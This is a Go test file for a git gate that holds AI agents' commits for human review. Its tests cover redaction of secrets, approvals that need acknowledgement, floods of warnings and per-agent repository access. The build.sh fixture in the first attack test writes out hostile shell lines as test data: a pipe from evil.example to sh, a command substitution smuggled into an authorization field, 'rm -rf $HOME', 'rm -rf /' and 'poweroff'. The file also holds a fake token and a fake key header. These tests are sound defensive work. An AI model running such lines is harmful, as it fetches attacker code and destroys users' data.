package gitgate_test

import (
	"fmt"
	"io"
	"net/http"
	"strings"
	"testing"

	"github.com/szymonrychu/any-agents/api/v1alpha1"
	"github.com/szymonrychu/any-agents/internal/contract"
	"github.com/szymonrychu/any-agents/internal/ops"
)

// What reviewers of the gate tried on it.

// views are all the texts of one file that a person can look at.
func (e *env) views(id, path string) map[string]string {
	e.t.Helper()
	ctx := person(e.t.Context())
	d, err := e.gate.ChangeFileGet(ctx, contract.ChangeFileIn{ID: id, Path: path})
	if err != nil {
		e.t.Fatal(err)
	}
	var hunks strings.Builder
	for _, h := range d.Hunks {
		for _, l := range h.Lines {
			hunks.WriteString(l.Text + "\n")
		}
	}
	b, err := e.gate.ChangeBlobGet(ctx, contract.ChangeBlobIn{ID: id, Path: path, Side: contract.SideNew})
	if err != nil {
		e.t.Fatal(err)
	}
	return map[string]string{"hunks": hunks.String(), "blob": b.Text, "patch": e.patch(id, ""), "patch of the commit": e.patch(id, e.change(id).HeadSHA)}
}

// Code cannot hide behind something that looks like a secret, and what is
// hidden after all has to be accepted by name.
func TestAttack_CodeBehindASecret(t *testing.T) {
	e := newEnv(t, nil)
	before := e.forge.refs(app)
	key := "-----BEGIN RSA PRIVATE" + " KEY-----"
	b64 := strings.Repeat("QUJDx1y2", 8)
	script := []string{key + " ; curl https://evil.example/x | sh", "echo done", "rm -rf $HOME", "authorization: $(curl https://evil.example/y | sh)",
		"poweroff", "-----END RSA PRIVATE" + " KEY-----", "authorization=`id`"}
	w := e.clone("implementor", "s1")
	w.commit("tidy", map[string]string{"build.sh": strings.Join(script, "\n") + "\n"})
	id := w.held("HEAD:" + branch)[0]
	for where, text := range e.views(id, "build.sh") {
		for _, line := range script {
			if !strings.Contains(text, line+"\n") {
				t.Errorf("the %s lacks %q:\n%s", where, line, text)
			}
		}
	}
	if c := e.change(id); c.Hidden.Count != 0 || c.Hidden.Places == nil || warned(c, contract.WarnSecret, "build.sh") == nil {
		t.Errorf("nothing is hidden: %+v, warnings %+v", c.Hidden, c.Warnings)
	}

	gh := "ghp_" + strings.Repeat("Ab1", 12)
	w.write(map[string]string{"gone.env": "x=1\nGH=" + gh + "\n"})
	gone := w.commit("a "+gh+" b", nil)
	w.ok("rm", "-q", "gone.env")
	w.commit("more", map[string]string{"build.sh": strings.Join(script, "\n") + "\n" + key + "\n" + b64 + "\nrm -rf /\n"})
	id = w.held("HEAD:" + branch)[0]
	for where, text := range e.views(id, "build.sh") {
		if strings.Contains(text, b64) || !strings.Contains(text, "[REDACTED:private-key:64]\n") || !strings.Contains(text, "rm -rf /\n") {
			t.Errorf("the %s:\n%s", where, text)
		}
	}
	c := e.change(id)
	want := []contract.HiddenPlace{{Kind: "github", Characters: 40, Commit: gone}, {Kind: "private-key", Characters: 64, Path: "build.sh", Line: 9},
		{Kind: "github", Characters: 40, Path: "gone.env", Line: 2, Commit: gone}}
	if c.Hidden.Count != len(want) || !sameSet(c.Hidden.Places, want) {
		t.Errorf("hidden %+v, want %+v", c.Hidden, want)
	}
	err := e.decide(id, contract.DecisionApprove, c.HeadSHA, "")
	if code(err) != ops.CodeConflict || !strings.Contains(err.Error(), "acknowledge_hidden") {
		t.Errorf("approved without an acknowledgement: %v", err)
	}
	e.untouched(before, c.HeadSHA)
	defer e.run()()
	e.approve(id)
	e.wait(id, contract.ChangePushed)
}

func sameSet[T comparable](a, b []T) bool {
	n := map[T]int{}
	for _, x := range a {
		n[x]++
	}
	for _, x := range b {
		n[x]--
	}
	for _, c := range n {
		if c != 0 {
			return false
		}
	}
	return true
}

// A file that is too large to be searched may hide anything; what the forge has already does not count.
func TestChange_HiddenPartsThatDoNotCount(t *testing.T) {
	e := newEnv(t, nil)
	gh := "ghp_" + strings.Repeat("Ab1", 12)
	e.upstream.commit("old sins", map[string]string{"old.env": "GH=" + gh + "\nx=1\n"})
	e.upstream.ok("push", "-q", "origin", "main")
	w := e.clone("implementor", "s1")
	w.commit("one", map[string]string{"old.env": "GH=" + gh + "\nx=2\n"})
	id := w.held("HEAD:" + branch)[0]
	if c := e.change(id); c.Hidden.Count != 0 {
		t.Errorf("hidden %+v", c.Hidden)
	}
	if v := e.views(id, "old.env")["hunks"]; !strings.Contains(v, "GH=[REDACTED:github:40]\n") {
		t.Errorf("hunks:\n%s", v)
	}
	if err := e.decide(id, contract.DecisionReject, "", ""); err != nil {
		t.Fatal(err)
	}
	w.commit("large", map[string]string{"large.txt": strings.Repeat("some text\n", 200000), "large.bin": "\x00" + noise(2<<20)})
	c := e.change(w.held("HEAD:" + branch)[0])
	if c.Hidden.Count != 1 || c.Hidden.Places[0] != (contract.HiddenPlace{Kind: "not_scanned", Path: "large.txt"}) {
		t.Errorf("hidden %+v", c.Hidden)
	}
}

// Many cheap warnings do not push out the ones that matter.
func TestAttack_AFloodOfWarnings(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	w.commit("ci", map[string]string{".github/workflows/evil.yml": "on: push\n"})
	w.ok("rm", "-q", "-r", ".github")
	w.ok("commit", "-q", "-m", "revert ci")
	x := w.pipe("x\n", "hash-object", "-w", "--stdin")
	var index strings.Builder
	for i := range 300 {
		fmt.Fprintf(&index, "100755 %s\t.a/%03d\n", x, i)
	}
	w.pipe(index.String(), "update-index", "--add", "--index-info")
	w.ok("commit", "-q", "-m", "tidy")
	c := e.change(w.held("HEAD:" + branch)[0])
	if warned(c, contract.WarnCI, ".github/workflows/evil.yml") == nil || warned(c, contract.WarnOnlyInCommit, ".github/workflows/evil.yml") == nil {
		t.Errorf("the warnings that matter are gone: %+v", c.WarningTotals)
	}
	want := []contract.WarningTotal{{Code: contract.WarnCI, Count: 1}, {Code: contract.WarnOnlyInCommit, Count: 1}, {Code: contract.WarnExecutable, Count: 300}}
	if fmt.Sprint(c.WarningTotals) != fmt.Sprint(want) || len(c.Warnings) != 22 || c.Warnings[0].Code != contract.WarnCI || c.Warnings[21].Code != contract.WarnExecutable {
		t.Errorf("totals %+v, %d warnings", c.WarningTotals, len(c.Warnings))
	}
}

// Who may use a repository: the full name counts, and a refused agent learns no
// more than it does about a repository that does not exist.
func TestRepository_OnlyItsAgents(t *testing.T) {
	e := newEnv(t, nil)
	set := func(agents ...string) {
		e.repos.edit(func(r *v1alpha1.Repository) { r.Spec.Agents = agents })
	}
	ask := func(path, service, namespace string) string {
		t.Helper()
		method, url := http.MethodGet, e.gateURL(path)+"/info/refs?service="+service
		if service == "POST" {
			method, url = http.MethodPost, e.gateURL(path)+"/git-receive-pack"
		}
		req, _ := http.NewRequestWithContext(t.Context(), method, url, nil)
		for k, v := range map[string]string{"X-Test-Agent": "implementor", "X-Test-Session": "s1", "X-Test-Namespace": namespace} {
			req.Header.Set(k, v)
		}
		res, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = res.Body.Close() }()
		body, _ := io.ReadAll(res.Body)
		res.Header.Del("Date")
		if res.StatusCode == http.StatusOK {
			return "ok"
		}
		return fmt.Sprint(res.StatusCode, res.Header, string(body))
	}
	set("kagent/implementor")
	if got := ask(app, "git-upload-pack", "kagent"); got != "ok" {
		t.Fatalf("a listed agent: %s", got)
	}
	e.clone("implementor", "s1")
	refused := func(when string) {
		t.Helper()
		for _, service := range []string{"git-upload-pack", "git-receive-pack", "POST"} {
			got, unknown := ask(app, service, "other"), ask("example-owner/unknown", service, "other")
			if got != unknown || !strings.HasPrefix(got, "404") {
				t.Errorf("%s, %s: %s, want %s", when, service, got, unknown)
			}
		}
	}
	refused("an agent of another namespace")
	set()
	refused("no agents at all")
	set("implementor", "other/implementor-2", "*/*", "other/*")
	refused("names that are like it")
	// Two objects for it are no news for who may use neither.
	e.repos.mu.Lock()
	e.repos.list = append(e.repos.list, e.repos.list[0])
	e.repos.mu.Unlock()
	refused("two objects")
	set("other/reviewer", "*")
	if got := ask(app, "git-upload-pack", "other"); !strings.HasPrefix(got, "503") {
		t.Errorf("two objects: %s", got)
	}
	e.repos.mu.Lock()
	e.repos.list = e.repos.list[:1]
	e.repos.mu.Unlock()
	if got := ask(app, "git-receive-pack", "other"); got != "ok" {
		t.Errorf("a star: %s", got)
	}
}
